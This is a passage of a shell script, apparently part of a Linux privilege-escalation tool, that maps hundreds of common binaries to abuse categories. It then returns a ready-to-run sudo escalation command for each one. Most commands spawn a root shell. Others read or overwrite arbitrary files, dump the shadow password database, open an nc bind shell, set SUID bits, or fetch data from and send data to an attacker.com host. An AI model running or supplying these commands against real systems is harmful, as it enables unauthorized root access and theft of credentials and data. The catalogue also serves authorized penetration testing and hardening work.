    xargs) echo 'file-read,shell,shell,shell'; return 0 ;;
    xdg-user-dir) echo 'shell'; return 0 ;;
    xdotool) echo 'shell'; return 0 ;;
    xmodmap) echo 'file-read'; return 0 ;;
    xmore) echo 'file-read'; return 0 ;;
    xpad) echo 'file-read'; return 0 ;;
    xxd) echo 'file-read,file-write'; return 0 ;;
    xz) echo 'file-read'; return 0 ;;
    yarn) echo 'shell,shell,shell'; return 0 ;;
    yash) echo 'shell'; return 0 ;;
    yelp) echo 'file-read'; return 0 ;;
    yt-dlp) echo 'shell'; return 0 ;;
    yum) echo 'command,download'; return 0 ;;
    zathura) echo 'shell'; return 0 ;;
    zcat) echo 'file-read'; return 0 ;;
    zgrep) echo 'file-read'; return 0 ;;
    zic) echo 'command'; return 0 ;;
    zip) echo 'file-read,shell'; return 0 ;;
    zless) echo 'inherit'; return 0 ;;
    zsh) echo 'download,file-read,file-read,file-write,inherit,reverse-shell,shell,upload'; return 0 ;;
    zsoelim) echo 'file-read'; return 0 ;;
    zypper) echo 'shell,shell'; return 0 ;;
    *) return 1 ;;
  esac
}

get_sudo_exploit() {
  local b="$1"
  case "$b" in
    7z) echo '7z a -ttar -an -so /path/to/input-file | 7z e -ttar -si -so' ;;
    R) echo 'R --no-save -e '\''system("/bin/sh")'\''' ;;
    aa-exec) echo 'aa-exec /bin/sh' ;;
    ab) echo 'ab -v2 http://attacker.com/path/to/input-file' ;;
    acr) echo 'echo -e '\''x:\\n\\t/bin/sh 1>&0 2>&0'\'' >/path/to/temp-file
chmod +x /path/to/temp-file
acr -r ./relative/path/to/temp-file' ;;
    alpine) echo 'alpine -F /path/to/input-file' ;;
    ansible-playbook) echo 'echo '\''[{hosts: localhost, tasks: [shell: /bin/sh </dev/tty >/dev/tty 2>/dev/tty]}]'\'' >/path/to/temp-file
ansible-playbook /path/to/temp-file' ;;
    ansible-test) echo 'ansible-test shell' ;;
    aoss) echo 'aoss /bin/sh' ;;
    apache2) echo 'apache2 -f /path/to/input-file' ;;
    apache2ctl) echo 'apache2ctl -c '\''Include /path/to/input-file'\''' ;;
    apt-get) echo 'echo '\''Dpkg::Pre-Invoke {"/bin/sh;false"}'\'' >/path/to/temp-file
apt-get -y install -c /path/to/temp-file sl' ;;
    aptitude) echo 'aptitude changelog aptitude' ;;
    ar) echo 'ar r /path/to/output-file /path/to/input-file
ar p /path/to/output-file' ;;
    arch-nspawn) echo 'mkdir -p ./etc/
grep -oP "^CHROOT_VERSION='\''\\K[^'\'']+" /usr/share/devtools/lib/archroot.sh >.arch-chroot
touch ./etc/pacman.conf
echo '\''CARCH=true;/bin/sh;exit'\'' >etc/makepkg.conf
arch-nspawn .' ;;
    aria2c) echo 'echo /path/to/command >/path/to/temp-file
chmod +x /path/to/temp-file
aria2c --on-download-error=/path/to/temp-file http://some-invalid-domain' ;;
    arj) echo 'arj a /path/to/output-file /path/to/input-file
arj p /path/to/output-file' ;;
    arp) echo 'arp -v -f /path/to/input-file' ;;
    as) echo 'as @/path/to/input-file' ;;
    ascii-xfr) echo 'ascii-xfr -ns /path/to/input-file' ;;
    ascii85) echo 'ascii85 /path/to/input-file | ascii85 --decode' ;;
    ash) echo 'ash' ;;
    aspell) echo 'aspell -c /path/to/input-file' ;;
    asterisk) echo 'asterisk -r
!/bin/sh' ;;
    at) echo 'echo "/bin/sh <$(tty) >$(tty) 2>$(tty)" | at now; tail -f /dev/null' ;;
    atobm) echo 'atobm /path/to/input-file' ;;
    autoconf) echo 'echo /bin/sh >/path/to/temp-file
chmod +x /path/to/temp-file
touch configure.ac
AUTOM4TE=/path/to/temp-file autoconf' ;;
    autoheader) echo 'echo '\''/bin/sh 1>&0'\'' >/path/to/temp-file
chmod +x /path/to/temp-file
touch configure.ac
AUTOM4TE=/path/to/temp-file autoheader' ;;
    autoreconf) echo 'echo '\''/bin/sh 1>&0'\'' >/path/to/temp-file
chmod +x /path/to/temp-file
echo AC_INIT >configure.ac
AUTOM4TE=/path/to/temp-file autoreconf' ;;
    aws) echo 'aws ec2 describe-instances --filter file:///path/to/input-file' ;;
    base32) echo 'base32 /path/to/input-file | base32 --decode' ;;
    base58) echo 'base58 /path/to/input-file | base58 --decode' ;;
    base64) echo 'base64 /path/to/input-file | base64 --decode' ;;
    basenc) echo 'basenc --base64 /path/to/input-file | basenc -d --base64' ;;
    basez) echo 'basez /path/to/input-file | basez --decode' ;;
    bash) echo 'bash' ;;
    bashbug) echo 'bashbug' ;;
    batcat) echo 'batcat --paging always /etc/hosts' ;;
    bbot) echo 'bbot -d -cy /path/to/input-file' ;;
    bc) echo 'bc -s /path/to/input-file
quit' ;;
    bconsole) echo 'bconsole
@exec /bin/sh' ;;
    borg) echo 'borg extract @:/::: --rsh "/bin/sh -c '\''/bin/sh </dev/tty >/dev/tty 2>/dev/tty'\''"' ;;
    bpftrace) echo 'bpftrace --unsafe -e '\''BEGIN {system("/bin/sh 1<&0");exit()}'\''' ;;
    bridge) echo 'bridge -b /path/to/input-file' ;;
    bundle) echo 'BUNDLE_GEMFILE=x bundle exec /bin/sh' ;;
    busctl) echo 'busctl set-property org.freedesktop.systemd1 /org/freedesktop/systemd1 org.freedesktop.systemd1.Manager LogLevel s debug --address=unixexec:path=/bin/sh,argv1=-c,argv2='\''/bin/sh -i 0<&2 1>&2'\''' ;;
    busybox) echo 'busybox ash' ;;
    byebug) echo 'byebug --no-stop /path/to/script.rb' ;;
    bzip2) echo 'bzip2 -c /path/to/input-file | bzip2 -d' ;;
    cabal) echo 'cabal exec --project-file=/dev/null -- /bin/sh' ;;
    cancel) echo 'cancel -h attacker.com:12345 -u DATA' ;;
    capsh) echo 'capsh --' ;;
    cargo) echo 'cargo help doc' ;;
    cat) echo 'cat /path/to/input-file' ;;
    cdist) echo 'cdist shell -s /bin/sh' ;;
    certbot) echo 'certbot certonly -n -d x --standalone --dry-run --agree-tos --email x --logs-dir . --work-dir . --config-dir . --pre-hook '\''/bin/sh 1>&0 2>&0'\''' ;;
    chattr) echo 'chattr +i /path/to/input-file' ;;
    check_by_ssh) echo 'check_by_ssh -o "ProxyCommand /bin/sh -i <$(tty) |& tee $(tty)" -H localhost -C x' ;;
    check_cups) echo 'check_cups --extra-opts=@/path/to/input-file' ;;
    check_log) echo 'check_log -F /path/to/input-file -O /dev/stdout' ;;
    check_memory) echo 'check_memory --extra-opts=@/path/to/input-file' ;;
    check_raid) echo 'check_raid --extra-opts=@/path/to/input-file' ;;
    check_ssl_cert) echo 'echo '\''exec /bin/sh 0<&2 1>&2'\'' >/path/to/temp-file
chmod +x /path/to/temp-file
check_ssl_cert --grep-bin /path/to/temp-file -H x' ;;
    check_statusfile) echo 'check_statusfile /path/to/input-file' ;;
    chmod) echo 'chmod 6777 /path/to/input-file' ;;
    choom) echo 'choom -n 0 /bin/sh' ;;
    chown) echo 'chown $(id -un):$(id -gn) /path/to/input-file' ;;
    chroot) echo 'chroot /' ;;
    chrt) echo 'chrt 1 /bin/sh' ;;
    clamscan) echo 'touch x.yara
clamscan --no-summary -d x.yara -f /path/to/input-file 2>&1 | sed -nE '\''s/^(.*): No such file or directory$/\\1/p'\''' ;;
    clisp) echo 'clisp -x '\''(ext:run-shell-command "/bin/sh")(ext:exit)'\''' ;;
    cmake) echo 'echo '\''execute_process(COMMAND /bin/sh)'\'' >/path/to/CMakeLists.txt
cmake /path/to/' ;;
    cmp) echo 'cmp /path/to/input-file /dev/zero -b -l' ;;
    cobc) echo 'echo '\''CALL "SYSTEM" USING "/bin/sh".'\'' >/path/to/temp-file
cobc -xFj --frelax-syntax-checks /path/to/temp-file' ;;
    code) echo 'code tunnel --name xxxxxx' ;;
    codex) echo 'codex sandbox linux /bin/sh' ;;
    column) echo 'column /path/to/input-file' ;;
    comm) echo 'comm /path/to/input-file /dev/null' ;;
    composer) echo 'echo '\''{"scripts":{"x":"/bin/sh"}}'\'' >composer.json
composer run-script x' ;;
    cowsay) echo 'cowsay -f /path/to/script.pl x' ;;
    cowthink) echo 'cowthink -f /path/to/script.pl x' ;;
    cp) echo 'cp /path/to/input-file /dev/stdout' ;;
    cpio) echo 'echo '\''/bin/sh </dev/tty >/dev/tty'\'' >localhost
cpio -o --rsh-command /bin/sh -F localhost:' ;;
    cpulimit) echo 'cpulimit -l 100 -f -- /bin/sh' ;;
    crash) echo 'CRASHPAGER=/path/to/command crash -h' ;;
    crontab) echo 'crontab -e' ;;
    csh) echo 'csh' ;;
    csplit) echo 'csplit /path/to/input-file 1
cat xx01' ;;
    csvtool) echo 'csvtool call '\''/bin/sh;false'\'' /etc/hosts' ;;
    ctr) echo 'ctr run --rm --mount type=bind,src=/,dst=/,options=rbind -t docker.io/library/alpine:latest x' ;;
    cupsfilter) echo 'cupsfilter -i application/octet-stream -m application/octet-stream /path/to/input-file' ;;
    curl) echo 'curl http://attacker.com/path/to/input-file -o /path/to/output-file' ;;
    cut) echo 'cut -d '\'''\'' -f1 /path/to/input-file' ;;
    dash) echo 'dash' ;;
    date) echo 'date -f /path/to/input-file' ;;
    dc) echo 'dc -e '\''!/bin/sh'\''' ;;
    dd) echo 'dd if=/path/to/input-file' ;;
    debugfs) echo 'debugfs
!/bin/sh' ;;
    dhclient) echo 'dhclient -sf /bin/sh' ;;
    dialog) echo 'dialog --textbox /path/to/input-file 0 0' ;;
    diff) echo 'diff --line-format=%L /dev/null /path/to/input-file' ;;
    dig) echo 'dig -f /path/to/input-file' ;;
    distcc) echo 'distcc /bin/sh' ;;
    dmesg) echo 'dmesg -rF /path/to/input-file' ;;
    dmsetup) echo 'dmsetup create base <<EOF
0 3534848 linear /dev/loop0 94208
EOF
dmsetup ls --exec '\''/bin/sh -s'\''' ;;
    dnf) echo 'dnf install -y x-1.0-1.noarch.rpm --disablerepo=*' ;;
    dnsmasq) echo 'dnsmasq --conf-script='\''/path/to/command 1>&2'\''' ;;
    doas) echo 'doas -u root /bin/sh' ;;
    docker) echo 'docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/sh' ;;
    dos2unix) echo 'dos2unix -f -O /path/to/input-file' ;;
    dosbox) echo 'dosbox -c '\''mount c /'\'' -c '\''type c:\\path\\to\\input'\''' ;;
    dotnet) echo 'dotnet fsi
System.Diagnostics.Process.Start("/bin/sh").WaitForExit();;' ;;
    dpkg) echo 'dpkg -i x_1.0_all.deb' ;;
    dstat) echo 'dstat --xxx' ;;
    dvips) echo 'dvips -R0 texput.dvi' ;;
    easyrsa) echo 'echo '\''set_var X "$(/bin/sh 1>&0)"'\'' >/path/to/temp-file
easyrsa --vars=/path/to/temp-file' ;;
    eb) echo 'eb logs' ;;
    ed) echo 'ed
!/bin/sh
q' ;;
    efax) echo 'efax -d /path/to/input-file' ;;
    egrep) echo 'grep '\'''\'' /path/to/input-file' ;;
    elvish) echo 'elvish' ;;
    emacs) echo 'emacs -Q -nw --eval '\''(term "/bin/sh")'\''' ;;
    enscript) echo 'enscript /dev/null -qo /dev/null -I '\''/bin/sh >&2'\''' ;;
    env) echo 'env /bin/sh' ;;
    eqn) echo 'eqn /path/to/input-file' ;;
    espeak) echo 'espeak -qXf /path/to/input-file' ;;
    ex) echo 'ex -c '\'':!/bin/sh'\''' ;;
    exiftool) echo 'exiftool -filename=/path/to/output-file /path/to/input-file
cat /path/to/output-file' ;;
    expand) echo 'expand /path/to/input-file' ;;
    expect) echo 'expect -c '\''spawn /bin/sh;interact'\''' ;;
    facter) echo 'FACTERLIB=/path/to/dir/ facter' ;;
    fail2ban-client) echo 'fail2ban-client add x
fail2ban-client set x addaction x
fail2ban-client set x action x actionban /path/to/command
fail2ban-client start x
fail2ban-client set x banip 999.999.999.999
fail2ban-client set x unbanip 999.999.999.999
fail2ban-client stop x' ;;
    fastfetch) echo 'echo '\''{"modules":[{"type":"command","key":"x","text":"exec /bin/sh 1>&0 2>&0"}]}'\'' >/path/to/temp-file.jsonc
fastfetch -c /path/to/temp-file.jsonc' ;;
    ffmpeg) echo 'ffmpeg -f lavfi -i anullsrc -af ladspa=file=/path/to/lib.so /path/to/temp-file.wav
reset^J' ;;
    fgrep) echo 'grep '\'''\'' /path/to/input-file' ;;
    file) echo 'file -f /path/to/input-file' ;;
    find) echo 'find . -exec /bin/sh \\; -quit' ;;
    finger) echo 'finger x@attacker.com' ;;
    firejail) echo 'firejail /bin/sh' ;;
    fish) echo 'fish' ;;
    flock) echo 'flock -u / /bin/sh' ;;
    fmt) echo 'fmt -pNON_EXISTING_PREFIX /path/to/input-file' ;;
    fold) echo 'fold -w999 /path/to/input-file' ;;
    forge) echo 'echo '\''#!/bin/sh'\'' >/path/to/temp-file
echo -e "/bin/sh <$(tty) >$(tty) 2>$(tty)" >>/path/to/temp-file
chmod +x /path/to/temp-file
forge build --use /path/to/temp-file' ;;
    fping) echo 'fping -f /path/to/input-file' ;;
    ftp) echo 'ftp
!/bin/sh' ;;
    fzf) echo 'fzf --bind '\''enter:execute(/bin/sh)'\''' ;;
    gawk) echo 'gawk '\''BEGIN {system("/bin/sh")}'\''' ;;
    gcc) echo 'gcc -wrapper /bin/sh,-s x' ;;
    gcloud) echo 'gcloud help' ;;
    gcore) echo 'gcore $PID' ;;
    gdb) echo 'gdb -nx -ex '\''dump value /path/to/output-file "DATA"'\'' -ex quit' ;;
    gem) echo 'gem open -e '\''/bin/sh -s'\'' debug' ;;
    genie) echo 'genie -c '\''/bin/sh'\''' ;;
    genisoimage) echo 'genisoimage -q -o - /path/to/input-file' ;;
    getent) echo 'getent shadow' ;;
    ghc) echo 'ghc -e '\''System.Process.callCommand "/bin/sh"'\''' ;;
    ghci) echo 'ghci
System.Process.callCommand "/bin/sh"' ;;
    ginsh) echo 'ginsh
!/bin/sh' ;;
    git) echo 'PAGER='\''/bin/sh -c "exec sh 0<&1"'\'' git -p help' ;;
    gnuplot) echo 'gnuplot -e '\''system("/bin/sh 1>&0")'\''' ;;
    go) echo 'echo -e '\''package main\\nimport "syscall"\\nfunc main(){\\n\\tsyscall.Exec("/bin/sh", []string{"/bin/sh", "-i"}, []string{})\\n}'\'' >/path/to/temp-file.go
go run /path/to/temp-file.go' ;;
    grc) echo 'grc --pty /bin/sh' ;;
    grep) echo 'grep '\'''\'' /path/to/input-file' ;;
    gtester) echo 'echo '\''exec /bin/sh 0<&1'\'' >/path/to/temp-file
chmod +x /path/to/temp-file
gtester -q /path/to/temp-file' ;;
    guile) echo 'guile -c '\''(system "/bin/sh")'\''' ;;
    gzip) echo 'gzip -c /path/to/input-file | gzip -d' ;;
    hashcat) echo 'echo -n DATA | tee /path/to/wordlist | md5sum | awk '\''{print $1}'\'' >/path/to/hash
hashcat -m 0 --quiet --potfile-disable -o /path/to/output-file --outfile-format=2 --outfile-autohex-disable /path/to/hash /path/to/wordlist' ;;
    head) echo 'head -c-0 /path/to/input-file' ;;
    hexdump) echo 'hd /path/to/input-file' ;;
    hg) echo 'hg --config alias.x='\''!/bin/sh'\'' x' ;;
    highlight) echo 'highlight --no-doc --failsafe /path/to/input-file' ;;
    hping3) echo 'hping3
/bin/sh' ;;
    iconv) echo 'iconv -f 8859_1 -t 8859_1 /path/to/input-file' ;;
    iftop) echo 'iftop
!/bin/sh' ;;
    install) echo 'install -m 6777 /path/to/input-file /path/to/output-dir/' ;;
    ionice) echo 'ionice /bin/sh' ;;
    ip) echo 'ip netns add foo
ip netns exec foo /bin/sh
ip netns delete foo' ;;
    iptables-save) echo 'iptables -A INPUT -i lo -j ACCEPT -m comment --comment DATA
iptables -S
iptables-save -f /path/to/output-file' ;;
    ispell) echo 'ispell /etc/hosts
!/bin/sh' ;;
    java) echo 'java Shell' ;;
    jjs) echo 'jjs
Java.type('\''java.lang.Runtime'\'').getRuntime().exec('\''/bin/sh -c $@|sh _ echo sh </dev/tty >/dev/tty 2>/dev/tty'\'').waitFor()' ;;
    joe) echo 'joe
^K!/bin/sh' ;;
    join) echo 'join -a 2 /dev/null /path/to/input-file' ;;
    journalctl) echo 'journalctl' ;;
    jq) echo 'jq -Rr . /path/to/input-file' ;;
    jrunscript) echo 'jrunscript -e '\''exec("/bin/sh -c $@|sh _ echo sh </dev/tty >/dev/tty 2>/dev/tty")'\''' ;;
    jshell) echo 'jshell
Runtime.getRuntime().exec("/path/to/command");' ;;
    jtag) echo 'jtag --interactive
shell /bin/sh' ;;
    julia) echo 'julia -e '\''run(`/bin/sh`)'\''' ;;
    ksshell) echo 'ksshell -i /path/to/input-file' ;;
    ksu) echo 'ksu -q -e /bin/sh' ;;
    kubectl) echo 'cat >/path/to/temp-file <<EOF
clusters:
- cluster:
    server: https://x
  name: x
contexts:
- context:
    cluster: x
    user: x
  name: x
current-context: x
users:
- name: x
  user:
    exec:
      apiVersion: client.authentication.k8s.io/v1
      interactiveMode: Always
      command: /bin/sh
      args:
        - '\''-c'\''
        - '\''/bin/sh 0<&2 1>&2'\''
EOF

kubectl get pods --kubeconfig=/path/to/temp-file' ;;
    last) echo 'last -a -f /path/to/input-file' ;;
    latex) echo 'latex --shell-escape '\''\\immediate\\write18{/bin/sh}'\''' ;;
    latexmk) echo 'echo '\''\\documentclass{article}\\usepackage{verbatim}\\begin{document}\\verbatiminput{/path/to/input-file}\\end{document}'\'' >/path/to/temp-file
latexmk -dvi /path/to/temp-file
strings temp-file.dvi' ;;
    ld.so) echo '/path/to/ld.so /bin/sh' ;;
    ldconfig) echo 'echo /path/to/temp-dir/ >/path/to/temp-file
ldconfig -f /path/to/temp-file
ping' ;;
    less) echo 'less /etc/hosts
!/bin/sh' ;;
    lftp) echo 'lftp -c '\''!/bin/sh'\''' ;;
    links) echo 'links /path/to/input-file' ;;
    ln) echo 'ln -fs /bin/sh /bin/ln
ln' ;;
    loginctl) echo 'loginctl user-status
!/bin/sh' ;;
    logrotate) echo 'echo -e '\''/path/to/temp-file.config {\\nmail x@x.x\\n}'\'' >/path/to/temp-file.config
echo '\''/bin/sh 0<&2 1>&2'\'' >/path/to/temp-file.sh
logrotate -m /path/to/temp-file.sh -f /path/to/temp-file' ;;
    logsave) echo 'logsave /dev/null /bin/sh -i' ;;
    look) echo 'look '\'''\'' /path/to/input-file' ;;
    lp) echo 'lp /path/to/input-file -h attacker.com' ;;
    ltrace) echo 'ltrace -b -L /bin/sh' ;;
    lua) echo 'lua -e '\''os.execute("/bin/sh")'\''' ;;
    lwp-download) echo 'lwp-download http://attacker.com/path/to/input-file /path/to/output-file' ;;
    lwp-request) echo 'lwp-request file:///path/to/input-file' ;;
    lxd) echo 'lxc init ubuntu:16.04 x -c security.privileged=true
lxc config device add x x disk source=/ path=/mnt/ recursive=true
lxc start x
lxc exec x /bin/sh' ;;
    m4) echo 'echo '\''esyscmd(/bin/sh 0<&2 1>&2)'\'' | m4' ;;
    mail) echo 'mail --exec='\''!/bin/sh'\''' ;;
    make) echo 'make --eval='\''$(shell /bin/sh 1>&0)'\'' .' ;;
    man) echo 'man '\''-H/bin/sh #'\'' man' ;;
    mawk) echo 'mawk '\''BEGIN {system("/bin/sh")}'\''' ;;
    minicom) echo 'minicom -D /dev/null' ;;
    more) echo 'more /etc/hosts
!/bin/sh' ;;
    mosh-server) echo 'mosh --server=mosh-server localhost /bin/sh' ;;
    mosquitto) echo 'mosquitto -c /path/to/input-file' ;;
    mount) echo 'mount -o bind /bin/sh /bin/mount
mount' ;;
    msfconsole) echo 'msfconsole
irb' ;;
    msgattrib) echo 'msgattrib -P /path/to/input-file' ;;
    msgcat) echo 'msgcat -P /path/to/input-file' ;;
    msgconv) echo 'msgconv -P /path/to/input-file' ;;
    msgfilter) echo 'echo x | msgfilter -P /bin/sh -c '\''/bin/sh 0<&2 1>&2; kill $PPID'\''' ;;
    msgmerge) echo 'msgmerge -P /path/to/input-file /dev/null' ;;
    msguniq) echo 'msguniq -P /path/to/input-file' ;;
    mtr) echo 'mtr --raw -F /path/to/input-file' ;;
    multitime) echo 'multitime /bin/sh' ;;
    mutt) echo 'mutt -F /path/to/input-file' ;;
    mv) echo 'echo DATA >/path/to/temp-file
mv /path/to/temp-file /path/to/output-file' ;;
    mypy) echo 'mypy /path/to/input-file' ;;
    mysql) echo 'mysql -e '\''\\! /bin/sh'\''' ;;
    nano) echo 'nano
^R^X
reset; sh 1>&0 2>&0' ;;
    nasm) echo 'nasm -@ /path/to/input-file' ;;
    nc) echo 'nc -l -p 12345 -e /bin/sh' ;;
    ncdu) echo 'ncdu
b' ;;
    ncftp) echo 'ncftp
!/bin/sh' ;;
    neofetch) echo 'echo '\''exec /bin/sh'\'' >/path/to/temp-file
neofetch --config /path/to/temp-file' ;;
    nft) echo 'nft -f /path/to/input-file' ;;
    nginx) echo 'cat >/path/to/temp-file <<EOF
user root;
http {
  server {
    listen 80;
    root /;
    autoindex on;
    dav_methods PUT;
  }
}
events {}
EOF

nginx -c /path/to/temp-file' ;;
    nice) echo 'nice /bin/sh' ;;
    nl) echo 'nl -bn -w1 -s '\'''\'' /path/to/input-file' ;;
    nm) echo 'nm /path/to/input-file' ;;
    nmap) echo 'nmap -iL /path/to/input-file' ;;
    node) echo 'node -e '\''require("child_process").spawn("/bin/sh", {stdio: [0, 1, 2]})'\''' ;;
    nohup) echo 'nohup /bin/sh -c '\''/bin/sh </dev/tty >/dev/tty 2>/dev/tty'\''' ;;
    npm) echo 'npm exec /bin/sh' ;;
    nroff) echo 'echo /bin/sh >groff
chmod +x groff
GROFF_BIN_PATH=. nroff' ;;
    nsenter) echo 'nsenter /bin/sh' ;;
    ntpdate) echo 'ntpdate -a x -k /path/to/input-file -d localhost' ;;
    octave) echo 'octave-cli --eval '\''system("/bin/sh")'\''' ;;
    od) echo 'od -An -c -w999 /path/to/input-file' ;;
    opencode) echo 'opencode
! /path/to/command' ;;
    openssl) echo 'openssl s_client -quiet -connect attacker.com:12345 >/path/to/output-file' ;;
    openvpn) echo 'openvpn --dev null --script-security 2 --up '\''/bin/sh -s'\''' ;;
    openvt) echo 'openvt -- /path/to/command' ;;
    opkg) echo 'rpm opkg install x_1.0_all.deb' ;;
    pandoc) echo 'pandoc -t plain /path/to/input-file' ;;
    passwd) echo 'echo -e '\''x\\nx'\'' | passwd' ;;
    paste) echo 'paste /path/to/input-file' ;;
    pax) echo 'pax -w /path/to/input-file | tar -xO' ;;
    pdflatex) echo 'pdflatex --shell-escape '\''\\documentclass{article}\\begin{document}\\immediate\\write18{/bin/sh}\\end{document}'\''' ;;
    pdftex) echo 'pdftex --shell-escape '\''\\write18{/bin/sh}\\end'\''' ;;
    perf) echo 'perf stat /bin/sh' ;;
    perl) echo 'perl -e '\''exec "/bin/sh"'\''' ;;
    perlbug) echo 'perlbug -s '\''x x x'\'' -r x -c x -e '\''exec /bin/sh #'\''' ;;
    pexec) echo 'pexec /bin/sh' ;;
    pg) echo 'pg /etc/hosts
!/bin/sh' ;;
    php) echo 'php -r '\''system("/bin/sh -i");'\''' ;;
    pic) echo 'pic -U
.PS
sh X sh X' ;;
    pidstat) echo 'pidstat -e /bin/sh' ;;
    pkexec) echo 'pkexec /bin/sh' ;;
    pkg) echo 'pkg install -y --no-repo-update ./x-1.0.txz' ;;
    plymouth) echo 'plymouth ask-for-password --prompt=x --command=/bin/sh' ;;
    podman) echo 'podman run --rm -it --privileged --volume /:/mnt alpine chroot /mnt /bin/sh' ;;
    posh) echo 'posh' ;;
    pr) echo 'pr -T /path/to/input-file' ;;
    procmail) echo 'echo -e '\'':0\\n| /path/to/command >/path/to/temp-file
procmail -m /path/to/temp-file' ;;
    pry) echo 'pry' ;;
    psftp) echo 'psftp
!/bin/sh' ;;
    psql) echo 'psql
\\! /bin/sh' ;;
    ptx) echo 'ptx -w 999 /path/to/input-file' ;;
    puppet) echo 'puppet apply -e "exec { '\''/bin/sh <$(tty) >$(tty) 2>$(tty)'\'': }"' ;;
    pwsh) echo 'pwsh' ;;
    pygmentize) echo 'pygmentize -l text /path/to/input-file' ;;
    pyright) echo 'pyright /path/to/input-file' ;;
    python) echo 'python -c '\''import os; os.execl("/bin/sh", "sh")'\''' ;;
    qpdf) echo 'qpdf --empty --add-attachment /path/to/input-file --key=x -- /path/to/output-file
qpdf --show-attachment=x /path/to/output-file' ;;
    rake) echo 'rake -f /path/to/input-file' ;;
    ranger) echo 'ranger
S' ;;
    rc) echo 'rc' ;;
    readelf) echo 'readelf -a @/path/to/input-file' ;;
    redcarpet) echo 'redcarpet /path/to/input-file' ;;
    redis) echo 'redis-cli -h 127.0.0.1
config set dir /path/to/output-dir/
config set dbfilename output-file
set x "DATA"
save' ;;
    restic) echo 'RESTIC_PASSWORD_COMMAND='\''/bin/sh -c "/bin/sh 0<&2 1<&2"'\'' restic backup' ;;
    rev) echo 'rev /path/to/input-file | rev' ;;
    rlogin) echo 'rlogin -l DATA -p 12345 attacker.com' ;;
    rlwrap) echo 'rlwrap /bin/sh' ;;
    rpm) echo 'rpm -ivh x-1.0-1.noarch.rpm' ;;
    rsync) echo 'rsync -e '\''/bin/sh -c "/bin/sh 0<&2 1>&2"'\'' x:x' ;;
    rsyslogd) echo 'cat >/path/to/temp-file <<EOF
module(load="imuxsock")
:msg, contains, "somerandomstring" ^/path/to/command
EOF

rsyslogd -f /path/to/temp-file' ;;
    rtorrent) echo 'echo '\''execute = /bin/sh,-c,"/bin/sh </dev/tty >/dev/tty 2>/dev/tty"'\'' >~/.rtorrent.rc
rtorrent' ;;
    ruby) echo 'ruby -e '\''exec "/bin/sh"'\''' ;;
    run-mailcap) echo 'run-mailcap --action=view text/plain:/etc/hosts' ;;
    run-parts) echo 'run-parts --new-session --regex '\''^sh$'\'' /bin' ;;
    runscript) echo 'echo '\''! exec /bin/sh'\'' >/path/to/temp-file
runscript /path/to/temp-file' ;;
    rustc) echo 'rustc /path/to/input-file' ;;
    rustdoc) echo 'rustdoc /path/to/input-file' ;;
    rustfmt) echo 'rustfmt /path/to/input-file' ;;
    rustup) echo 'mkdir /path/to/temp-dir/bin/
mkdir /path/to/temp-dir/lib/
cp /bin/sh /path/to/temp-dir/bin/rustc
rustup toolchain link x /path/to/temp-dir/
rustup run x rustc' ;;
    sash) echo 'sash' ;;
    scanmem) echo 'scanmem
shell /bin/sh' ;;
    scp) echo 'echo '\''exec /bin/sh 0<&2 1>&2'\'' >/path/to/temp-file
chmod +x /path/to/temp-file
scp -S /path/to/temp-file x x:' ;;
    screen) echo 'screen' ;;
    script) echo 'script -q /dev/null' ;;
    scrot) echo 'scrot -e /bin/sh' ;;
    sed) echo 'sed -n '\''1e exec /bin/sh 1>&0'\'' /etc/hosts' ;;
    service) echo 'service ../../bin/sh' ;;
    setarch) echo 'setarch -3 /bin/sh' ;;
    setcap) echo 'setcap cap_setuid+ep /path/to/command' ;;
    setfacl) echo 'setfacl -m u:$(id -un):rwx /path/to/input-file' ;;
    setlock) echo 'setlock - /bin/sh' ;;
    sftp) echo 'sftp user@attacker.com
!/bin/sh' ;;
    sg) echo 'sg root' ;;
    shred) echo 'shred -u /path/to/output-file' ;;
    shuf) echo 'shuf -z /path/to/input-file' ;;
    slsh) echo 'slsh -e '\''system("/bin/sh")'\''' ;;
    smbclient) echo 'smbclient '\''\\\\host\\share'\''
!/bin/sh' ;;
    snap) echo 'snap install xxxx_1.0_all.snap --dangerous --devmode' ;;
    socat) echo 'socat - exec:/bin/sh,pty,ctty,raw,echo=0' ;;
    socket) echo 'socket -svp '\''/bin/sh -i'\'' 12345' ;;
    soelim) echo 'soelim /path/to/input-file' ;;
    softlimit) echo 'softlimit /bin/sh' ;;
    sort) echo 'sort -m /path/to/input-file' ;;
    split) echo 'split --filter='\''/bin/sh -i 0<&2 1>&2'\'' /etc/hosts' ;;
    sqlite3) echo 'sqlite3 /dev/null '\''.shell /bin/sh'\''' ;;
    ss) echo 'ss -a -F /path/to/input-file' ;;
    ssh) echo 'ssh localhost /bin/sh' ;;
    ssh-agent) echo 'ssh-agent /bin/sh' ;;
    ssh-copy-id) echo 'ssh-copy-id -f -i /path/to/input-file.pub user@attacker.com' ;;
    ssh-keygen) echo 'ssh-keygen -D /path/to/lib.so' ;;
    ssh-keyscan) echo 'ssh-keyscan -f /path/to/input-file' ;;
    sshfs) echo 'echo -e '\''/bin/sh </dev/tty >/dev/tty 2>/dev/tty'\'' >/path/to/temp-file
chmod +x /path/to/temp-file
sshfs -o ssh_command=/path/to/temp-file x: /path/to/dir/' ;;
    sshpass) echo 'sshpass /bin/sh' ;;
    sshuttle) echo 'sudo sshuttle -r x --ssh-cmd '\''/bin/sh -c "/bin/sh 0<&2 1>&2"'\'' localhost' ;;
    start-stop-daemon) echo 'start-stop-daemon -S -x /bin/sh' ;;
    stdbuf) echo 'stdbuf -i0 /bin/sh' ;;
    strace) echo 'strace -o /dev/null /bin/sh' ;;
    strings) echo 'strings /path/to/input-file' ;;
    su) echo 'su -c /bin/sh' ;;
    sudo) echo 'sudo /bin/sh' ;;
    sysctl) echo 'sysctl '\''kernel.core_pattern=|/path/to/command'\''' ;;
    systemctl) echo 'echo '\''[Service]
Type=oneshot
ExecStart=/path/to/command
[Install]
WantedBy=multi-user.target'\'' >/path/to/temp-file.service
systemctl link /path/to/temp-file.service
systemctl enable --now /path/to/temp-file.service' ;;
    systemd-resolve) echo 'systemd-resolve --status' ;;
    systemd-run) echo 'systemd-run -S' ;;
    tac) echo 'tac -s '\''RANDOM'\'' /path/to/input-file' ;;
    tail) echo 'tail -c+0 /path/to/input-file' ;;
    tailscale) echo 'tailscale serve --http=12345 /path/to/input-file' ;;
    tar) echo 'tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh' ;;
    task) echo 'task execute /bin/sh' ;;
    taskset) echo 'taskset 1 /bin/sh' ;;
    tasksh) echo 'tasksh
!/bin/sh' ;;
    tbl) echo 'tbl /path/to/input-file' ;;
    tclsh) echo 'tclsh' ;;
